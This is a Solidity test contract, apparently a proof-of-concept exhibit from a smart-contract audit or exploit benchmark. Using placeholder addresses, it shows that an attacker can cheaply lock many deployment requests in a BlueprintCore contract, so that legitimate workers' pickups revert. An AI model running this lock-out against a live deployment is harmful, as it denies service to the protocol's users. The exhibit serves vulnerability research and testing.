// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L05_r1 is ExhibitHarness {
    address constant VICTIM = address(0xCAFE);
    address constant WORKER2 = address(0x1234);
    address constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Probe BEFORE: legitimate worker picks up an open request -> succeeds
        bytes32 projA = bytes32(uint256(0xA1));
        bytes32 reqA = _createRequest(VICTIM, projA, "proposalA");
        bytes memory pickupA = abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projA, reqA));
        vm.prank(WORKER2);
        bool okBefore = _probe("legitWorkerPickup", address(blueprint), pickupA);
        assertTrue(okBefore, "legit pickup should succeed before attack");

        // Attack: attacker worker locks many requests cheaply, no quota/bond
        uint256 gasBefore = gasleft();
        for (uint256 i = 0; i < 5; i++) {
            bytes32 proj = bytes32(uint256(0xB0 + i));
            bytes32 req = _createRequest(VICTIM, proj, "proposalB");
            vm.prank(ATTACKER);
            bool accepted = blueprint.submitDeploymentRequest(proj, req);
            assertTrue(accepted, "attacker pickup failed");
        }
        uint256 gasUsed = gasBefore - gasleft();
        assertLt(gasUsed, 1_000_000, "locks should be cheap");

        // Project B: attacker pre-empts, then fresh legit worker pickup must revert
        bytes32 projB = bytes32(uint256(0xC1));
        bytes32 reqB = _createRequest(VICTIM, projB, "proposalC");
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projB, reqB);

        bytes memory pickupB = abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projB, reqB));
        vm.prank(WORKER2);
        bool okAfter = _probe("legitWorkerPickup", address(blueprint), pickupB);
        assertFalse(okAfter, "legit pickup should be blocked after attacker lock");
    }

    function _createRequest(address user, bytes32 proj, string memory prop) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(proj, prop, "https://app.crestal.network");
    }
}
